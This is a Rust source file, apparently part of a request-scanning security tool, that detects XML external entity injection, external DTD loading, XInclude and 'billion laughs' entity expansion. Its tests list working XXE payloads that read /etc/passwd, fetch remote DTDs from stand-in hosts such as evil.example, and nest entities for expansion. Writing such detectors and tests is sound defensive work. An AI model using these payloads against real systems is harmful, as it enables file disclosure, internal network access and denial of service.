//! XML external entity injection and related XML inclusion tricks.

use super::util::{find, has, hit};
use crate::{Category, Hit, Kind, Severity, ValueDetector};

pub struct Xxe;

impl ValueDetector for Xxe {
    fn name(&self) -> &'static str {
        "xxe"
    }

    fn applies(&self, kind: Kind) -> bool {
        kind.is_parameter() || matches!(kind, Kind::BodyRaw | Kind::FileContent)
    }

    fn detect(&self, bytes: &[u8], _kind: Kind) -> Option<Hit> {
        let head = &bytes[..bytes.len().min(64 * 1024)];
        if find(head, b"<!").is_none() && find(head, b"include").is_none() && find(head, b"import").is_none() {
            return None;
        }
        let lower = head.to_ascii_lowercase();
        let cat = Category::Xxe;
        // XML Schema pulling in another schema from a URL.
        for tag in [&b"<xs:include"[..], b"<xs:import", b"<xs:redefine", b"<xsd:include", b"<xsd:import", b"<xsl:include", b"<xsl:import"] {
            if let Some(i) = find(&lower, tag) {
                let decl = &lower[i..lower.len().min(i + 300)];
                if has(decl, "schemalocation") || has(decl, "href") {
                    return hit(cat, Severity::Critical, "XML schema or stylesheet including an external resource");
                }
            }
        }
        let mut from = 0;
        let mut entities = 0;
        let mut nested = 0;
        while let Some(i) = find(&lower[from..], b"<!entity") {
            let at = from + i + 8;
            from = at;
            entities += 1;
            let decl = &lower[at..lower.len().min(at + 400)];
            let decl = &decl[..decl.iter().position(|&b| b == b'>').unwrap_or(decl.len())];
            let parameter = decl.trim_ascii_start().starts_with(b"%");
            // The external identifier is a keyword outside the quotes.
            let unquoted: Vec<u8> = {
                let mut out = Vec::new();
                let mut quote = None;
                for &b in decl {
                    match quote {
                        Some(q) if b == q => quote = None,
                        Some(_) => {}
                        None if b == b'"' || b == b'\'' => {
                            quote = Some(b);
                            out.push(b'"');
                        }
                        None => out.push(b),
                    }
                }
                out
            };
            if (has(&unquoted, " system") || has(&unquoted, " public") || has(&unquoted, "\tsystem")) && unquoted.contains(&b'"') {
                let what = if parameter { "external parameter entity" } else { "external entity" };
                return hit(cat, Severity::Critical, format!("XML {what} declaration"));
            }
            if find(decl, b"&").is_some() || find(decl, b"%").is_some_and(|p| p > 2) {
                nested += 1;
            }
        }
        if entities >= 3 && nested >= 2 {
            return hit(cat, Severity::High, "nested XML entity expansion (billion laughs)");
        }
        // An external DTD: <!DOCTYPE x SYSTEM "http://…">. The W3C public
        // doctypes of ordinary HTML and SVG do not count.
        if let Some(i) = find(&lower, b"<!doctype") {
            let decl = &lower[i..lower.len().min(i + 300)];
            let decl = &decl[..decl.iter().position(|&b| b == b'>' || b == b'[').unwrap_or(decl.len())];
            if let Some(s) = find(decl, b" system") {
                let target = decl[s + 7..].trim_ascii_start();
                let target = target.strip_prefix(b"\"").or_else(|| target.strip_prefix(b"'")).unwrap_or(target);
                if !target.starts_with(b"about:") && !has(target, "www.w3.org/") && !target.is_empty() {
                    return hit(cat, Severity::Critical, "XML DOCTYPE loading an external DTD");
                }
            }
        }
        if let Some(i) = find(&lower, b":include ").or_else(|| find(&lower, b"<xi:include")) {
            let decl = &lower[i..lower.len().min(i + 300)];
            if has(decl, "href") && (has(&lower, "xinclude") || has(decl, "parse=")) {
                return hit(cat, Severity::Critical, "XInclude of an external resource");
            }
        }
        None
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn score(v: &str) -> u32 {
        Xxe.detect(v.as_bytes(), Kind::BodyRaw).map_or(0, |h| h.severity.score())
    }

    #[test]
    fn attacks() {
        for v in [
            "<?xml version=\"1.0\"?><!DOCTYPE foo [ <!ENTITY xxe SYSTEM \"file:///etc/passwd\"> ]><a>&xxe;</a>",
            "<!DOCTYPE foo [ <!ENTITY xxe SYSTEM \"http://internal.example/\"> ]>",
            "<!DOCTYPE stockCheck [<!ENTITY % xxe SYSTEM \"http://x.example\"> %xxe; ]>",
            "<!DOCTYPE r [<!ENTITY % remote PUBLIC 'x' 'http://x.example/a.dtd'> %remote;]>",
            "<!DOCTYPE foo SYSTEM \"http://evil.example/x.dtd\"><foo/>",
            "<foo xmlns:xi=\"http://www.w3.org/2001/XInclude\"><xi:include parse=\"text\" href=\"file:///etc/passwd\"/></foo>",
        ] {
            assert_eq!(score(v), 5, "{v}");
        }
        assert_eq!(score("<!DOCTYPE l [<!ENTITY a \"aaaa\"><!ENTITY b \"&a;&a;&a;\"><!ENTITY c \"&b;&b;&b;\">]><l>&c;</l>"), 4);
    }

    #[test]
    fn benign() {
        for v in [
            "<!DOCTYPE html><html><body>system public</body></html>",
            "<!DOCTYPE html PUBLIC \"-//W3C//DTD XHTML 1.0 Strict//EN\" \"http://www.w3.org/TR/xhtml1/DTD/xhtml1-strict.dtd\">",
            "<!DOCTYPE svg PUBLIC \"-//W3C//DTD SVG 1.1//EN\" \"http://www.w3.org/Graphics/SVG/1.1/DTD/svg11.dtd\">",
            "<?xml version=\"1.0\"?><a><b>include this</b></a>",
            "<!DOCTYPE a [<!ENTITY copy \"(c) the public system\">]><a>&copy;</a>",
            "<!-- comment --><x/>",
            "<!DOCTYPE html SYSTEM \"about:legacy-compat\">",
        ] {
            assert_eq!(score(v), 0, "{v}");
        }
    }
}
